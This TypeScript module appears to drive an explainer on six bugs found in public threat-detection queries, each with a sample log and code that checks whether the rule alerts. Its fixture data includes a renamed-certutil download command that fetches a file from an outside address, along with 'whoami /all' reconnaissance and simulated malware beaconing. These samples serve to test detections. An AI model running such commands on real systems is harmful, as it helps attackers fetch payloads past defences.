/**
 * Six kinds of bug found in public detection rules, each as one small rule and a log that shows it.
 * What a rule answers is worked out here from the log, for the query as found and as corrected.
 */
import { QUERIES } from './queries.ts';

export interface Answer {
  text: string;
  right: boolean;
}

export interface Bug {
  id: string;
  name: string;
  /** What a contract asks of the rule, and the query as found does not give. */
  asks: string;
  found: keyof typeof QUERIES;
  /** The lines of the query that hold the bug, then the lines that correct it. */
  marked: readonly number[];
  fixed: { query: keyof typeof QUERIES; marked: readonly number[]; why: string };
  /** The lines to show, where the whole query is long. */
  part?: readonly [number, number];
  columns: readonly string[];
  /** The log, with the rows that decide the answer first in `hot`. */
  rows: readonly (readonly string[])[];
  hot: readonly number[];
  more?: string;
  should: string;
  answer(corrected: boolean): Answer;
  why: string;
}

const alerts = (yes: boolean, wanted: boolean): Answer => ({ text: yes ? 'Alert' : 'No alert', right: yes === wanted });

/** Kusto's `has`, close enough for these command lines: the text between characters that are not letters or digits. */
const has = (text: string, term: string) => new RegExp(`(^|[^a-z0-9])${term.replace(/^\W/, '')}($|[^a-z0-9])`, 'i').test(text);

/**
 * Whether the exclusion of the health probe keeps an event. In ES|QL a comparison with null is null, and
 * WHERE keeps only what is true, so the query as found drops an event without a user agent.
 */
export const keepsAgent = (agent: string | null, corrected: boolean) =>
  agent === null ? corrected : agent !== 'HealthProbe/2.1';

interface Connection {
  /** Seconds. */
  t: number;
  to: string;
}
const SITES = ['news.example', 'mail.example', 'cdn.example', 'maps.example'];
/** A beacon once a minute, and one request to somewhere else at an uneven time after each. */
export const CONNECTIONS: readonly Connection[] = Array.from({ length: 40 }, (_, i) => [
  { t: i * 60, to: '198.51.100.7' },
  { t: i * 60 + 6 + ((i * 17) % 47), to: SITES[(i * 3) % 4] },
]).flat();
export const BEATS = 30;

/** Whether some destination has 30 equal gaps, measured to the next connection of any or of the same destination. */
export function beaconAlerts(log: readonly Connection[], sameDestination: boolean): boolean {
  const beats = new Map<string, number>();
  log.forEach((c, i) => {
    const next = log.slice(i + 1).find((n) => !sameDestination || n.to === c.to);
    if (!next) return;
    const key = `${c.to} ${next.t - c.t}`;
    beats.set(key, (beats.get(key) ?? 0) + 1);
  });
  return Math.max(0, ...beats.values()) >= BEATS;
}

const clock = (s: number) => `10:${String(Math.floor(s / 60)).padStart(2, '0')}:${String(s % 60).padStart(2, '0')}`;
const WHOAMI = { line: 'whoami /all', parent: 'cmd.exe' };
const SIGN_INS = [
  { at: '09:02', ip: '203.0.113.90' },
  { at: '11:47', ip: '198.51.100.7' },
];
const CHANGE = { app: 'Holiday planner', permission: 'User.Read' };
const WATCHED = ['Mail.ReadWrite', 'RoleManagement.ReadWrite.Directory'];
const COPY = { file: 'update.exe', original: 'CertUtil.exe', line: 'update.exe -urlcache -f http://198.51.100.7/a' };

export const BUGS: readonly Bug[] = [
  {
    id: 'field',
    name: 'It reads the wrong field',
    asks: 'Every “whoami /all” raises an alert.',
    found: 'parentA',
    marked: [2],
    fixed: { query: 'parentB', marked: [2], why: 'It now reads the command line of whoami itself.' },
    columns: ['FileName', 'ProcessCommandLine', 'InitiatingProcessCommandLine'],
    rows: [['whoami.exe', WHOAMI.line, WHOAMI.parent]],
    hot: [0],
    should: 'Alert',
    answer: (corrected) => alerts(has(corrected ? WHOAMI.line : WHOAMI.parent, '/all'), true),
    why: 'It looks for /all in the command line of the program that started whoami, which is a plain cmd.exe when someone types the command. A test that runs “cmd /c whoami /all” passes, because then the text is in both.',
  },
  {
    id: 'list',
    name: 'The watchlist is never checked',
    asks: 'Nothing but a watched permission raises an alert.',
    found: 'listA',
    part: [3, 13],
    marked: [10, 12],
    fixed: { query: 'listB', marked: [12], why: 'The condition now uses what the outcome section worked out.' },
    columns: ['Application', 'Permission added', 'On the watchlist'],
    rows: [[CHANGE.app, CHANGE.permission, WATCHED.includes(CHANGE.permission) ? 'yes' : 'no']],
    hot: [0],
    should: 'No alert',
    answer: (corrected) => alerts(corrected ? WATCHED.includes(CHANGE.permission) : true, false),
    why: 'The list is read in the outcome section, which only describes the alert. The condition asks for any change at all, so every update of an application alerts, whatever is on the list.',
  },
  {
    id: 'null',
    name: 'An exclusion hides more than it names',
    asks: 'The exclusion hides the health probe and nothing else.',
    found: 'nullA',
    marked: [2],
    fixed: { query: 'nullB', marked: [2, 3], why: 'A sign-in without a user agent now stays in.' },
    columns: ['user.name', 'event.outcome', 'user_agent.original'],
    rows: [['chen', 'failure', '(none)']],
    hot: [0],
    should: 'Alert',
    answer: (corrected) => alerts(keepsAgent(null, corrected), true),
    why: 'In ES|QL, comparing a missing value with != gives neither true nor false, and WHERE drops the event. A script that sends no user agent is excluded together with the probe.',
  },
  {
    id: 'evidence',
    name: 'The alert names the wrong address',
    asks: 'The alert carries the address of the latest risky sign-in.',
    found: 'latestA',
    marked: [2],
    fixed: { query: 'latestB', marked: [2], why: 'It now takes the row with the latest time, and the address from that row.' },
    columns: ['TimeGenerated', 'UserPrincipalName', 'IPAddress'],
    rows: SIGN_INS.map((s) => [s.at, 'chen@example.com', s.ip]),
    hot: [1],
    should: `Alert on ${SIGN_INS[1].ip}`,
    answer: (corrected) => {
      const { ip } = [...SIGN_INS].sort((a, b) => (corrected ? (a.at < b.at ? 1 : -1) : a.ip < b.ip ? 1 : -1))[0];
      return { text: `Alert on ${ip}`, right: ip === SIGN_INS[1].ip };
    },
    why: 'The two arguments of arg_max are swapped. It finds the greatest address in alphabetical order, not the latest. The rule alerts on time and looks healthy, and the analyst blocks the wrong address.',
  },
  {
    id: 'noise',
    name: 'Normal traffic hides the attack',
    asks: 'No other event can stop the alert.',
    found: 'beaconA',
    marked: [1, 2],
    fixed: { query: 'beaconB', marked: [1, 2], why: 'Each gap is now measured to the next connection with the same destination.' },
    columns: ['Time', 'SourceIP', 'DestinationIP'],
    rows: CONNECTIONS.slice(0, 4).map((c) => [clock(c.t), '10.0.4.18', c.to]),
    hot: [0, 2],
    more: `and so on, for ${CONNECTIONS.length / 2} minutes`,
    should: 'Alert',
    answer: (corrected) => alerts(beaconAlerts(CONNECTIONS, corrected), true),
    why: 'The malware calls home every 60 seconds, but the rule measures the gap to the computer’s next connection of any kind. One ordinary request in between, and no two gaps are the same.',
  },
  {
    id: 'rename',
    name: 'A renamed copy gets past',
    asks: 'The rule still alerts when the program is renamed.',
    found: 'renameA',
    marked: [1],
    fixed: { query: 'renameB', marked: [2], why: 'The original name is stored inside the file, and a copy keeps it.' },
    columns: ['FileName', 'Original file name', 'ProcessCommandLine'],
    rows: [[COPY.file, COPY.original, COPY.line]],
    hot: [0],
    should: 'Alert',
    answer: (corrected) => alerts([COPY.file, ...(corrected ? [COPY.original] : [])].some((f) => /^certutil\.exe$/i.test(f)) && has(COPY.line, 'urlcache'), true),
    why: 'The rule knows certutil by its file name, so copying it to another name is enough. We checked 1,193 public rules on process starts, and a renamed program got past 440 of them.',
  },
];
